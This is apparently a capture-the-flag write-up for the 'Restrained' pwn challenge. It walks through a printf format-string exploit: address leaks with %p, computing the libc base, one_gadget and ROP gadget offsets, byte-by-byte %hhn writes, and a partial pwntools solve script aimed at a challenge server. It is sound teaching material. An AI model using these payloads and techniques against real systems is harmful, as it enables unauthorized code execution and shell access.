# Restrained

**Snyk Fetch the Flag 2026** | PWN | Medium

> "We are all restrained by our environment & capabilities"

## What We're Working With

The binary gives you 16 rounds. Each round you get to type 24 bytes, and it prints them back via `printf(buf)` — format string vulnerability.

```
$ checksec chall
    Arch:     amd64-64-little
    RELRO:    Partial RELRO
    Stack:    Canary found
    NX:       NX enabled
    PIE:      PIE enabled
```

Everything enabled. Target: Ubuntu 25.10, glibc 2.42.

## Finding the Bug

Disassembling with objdump shows `vuln()`:

```c
void vuln() {
    char buf[24];  // at rbp-0x20
    for (int i = 0; i < 16; i++) {
        read(0, buf, 24);    // reads 24 bytes
        printf(buf);          // FORMAT STRING VULN!
        putchar('\n');
    }
}
```

The `printf(buf)` is the vulnerability. Instead of `printf("%s", buf)`, our input IS the format string. So we can use format specifiers like `%p` to leak values and `%n` to write to memory.

## Step 1 — Leaking Addresses

First, let's see what's on the stack:

```
Enter something: %p.%p.%p
0x7ffd1234abcd.0x55a0deadbeef.0x7f4c0bf53575
```

It's leaking memory addresses! Now we need to find the right offsets. After some brute forcing:

```python
payload = b"%17$p.%12$p.%18$p.%19$p\x00"
```

This gives us:
- `%17$p` — main's return address (a libc address)
- `%12$p` — saved RBP (tells us where the stack is)
- `%18$p` / `%19$p` — current values at our write targets (for optimization)

## Step 2 — Computing the Libc Base

The challenge gives you a Docker container with the exact libc version. Offsets in fixed libc versions are always the same:

```
$ objdump -d libc.so.6 | grep -B1 "2a575"
  2a570:  ff d0    call   rax
  2a575:  89 c7    mov    edi,eax     ← this is where main returns into libc
```

So: `libc_base = leaked_addr - 0x2a575`. The base always ends with `000` (page-aligned) — good sanity check.

## Step 3 — Finding Gadgets

We can't just jump to `system("/bin/sh")` because glibc 2.42's `system()` has a `movaps` instruction requiring 16-byte stack alignment. Pain.

Instead, we use `one_gadget` to find magic addresses that spawn a shell:

```
$ one_gadget libc.so.6
0xf8d09 execve("/bin/sh", ...)
  constraints: r15 == NULL, r14 == NULL
```

And a gadget to satisfy the r15 constraint:

```
$ ropper --file libc.so.6 --search "pop r15; ret"
0x11b8b9: pop r15; ret
```

Lucky for us, `vuln()` already does `xor r14, r14` in its epilogue — so r14 is already 0 when we return.

## Step 4 — The Write Technique

Here's the trick: with 24 bytes, we can fit a format string (16 bytes) + a target address (8 bytes):

```python
# Write single byte 0xAB to address 0x7fff12345678
fmt = b"%171c%10$hhn"        # print 0xAB chars, write count to [%10$]
fmt = fmt.ljust(16, b'\x00') # pad to 16 bytes
payload = fmt + p64(0x7fff12345678)  # 16 + 8 = 24 bytes exactly
```

`%hhn` writes a single byte (the number of chars printed so far, mod 256). One byte per round. With 16 rounds total, we use round 0 for leaking and have 15 rounds for writing.

## Step 5 — The ROP Chain

We overwrite main's return address (at `saved_rbp + 8`) with a 3-slot ROP chain:

```
target+0:   pop r15; ret     ← partial overwrite of existing libc addr
target+8:   0x0              ← popped into r15 (satisfies constraint)
target+16:  execve_og        ← shell!
```

**Optimization**: We leak current values at target+8 and target+16, then only write bytes that differ. Usually 12-15 byte writes total.

~6% of the time ASLR byte carries push us over 15 — just retry with fresh randomization.

**Why execve, not posix_spawn?** posix_spawn creates a child process. The parent crashes, socket dies, child shell dies with it. `execve` replaces the process, keeping the socket alive. Always use `execve` one_gadgets for remote exploits.

## Solve Script

```python
from pwn import *
import sys, re, time

HOST, PORT = "143.198.242.59", 44316
LIBC_RET_OFF = 0x2a575
POP_R15_RET  = 0x11b8b9
EXECVE_OG    = 0xf8d09

context.arch = 'amd64'

def write_byte(p, val, addr):
    fmt = b"%10$hhn" if val == 0 else f"%{val}c%10$hhn".encode()
    p.send(fmt.ljust(16, b'\x00') + p64(addr))
    time.sleep(0.15)

def solve():
    p = remote(HOST, PORT)
    p.recv(4096, timeout=3)
    p.send(b"%17$p.%12$p.%18$p.%19$p\x00")
    time.sleep(0.3)
    resp = p.recv(4096, timeout=3).decode(errors='replace')
    # ... parse leaks, compute addresses ...
    # ... write byte-by-byte ROP chain ...
    # ... send dummy rounds to finish the 16-round loop ...
    # → vuln() returns → main() returns → ROP chain → execve → shell!
```

(Full script in [`solve_restrained.py`](solve_restrained.py))

## Result

```
[*] Writes needed: 13/15
[+] SHELL!
[+] FLAG: flag{n0_l1m1ts_c4nt_h0ld_m3_b4ck_ff1879}
[+] SOLVED on attempt 1!
```

The whole trick here is fitting everything into 24 bytes per round and 16 rounds total. You leak in round 0, write one byte per round after that, and hope ASLR doesn't screw your byte budget. If it does, just retry — each connection gets fresh randomization.

## Files

- [`solve_restrained.py`](solve_restrained.py) — full exploit with retry loop and auto byte optimization
- [`chall`](chall) — challenge binary
- [`Dockerfile`](Dockerfile) — Docker environment
